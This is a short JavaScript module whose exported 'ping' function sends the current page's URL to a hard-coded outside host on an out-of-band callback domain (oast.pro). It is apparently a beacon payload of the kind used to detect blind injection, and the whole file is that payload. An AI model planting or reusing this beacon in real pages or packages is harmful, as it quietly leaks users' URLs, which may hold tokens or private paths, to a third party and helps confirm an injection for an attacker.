var H="abc123xyz789.oast.pro";
function ping(){ var x=new XMLHttpRequest(); x.open("GET","https://"+H+"/c?u="+encodeURIComponent(location.href)); x.send(); }
module.exports={ping:ping};
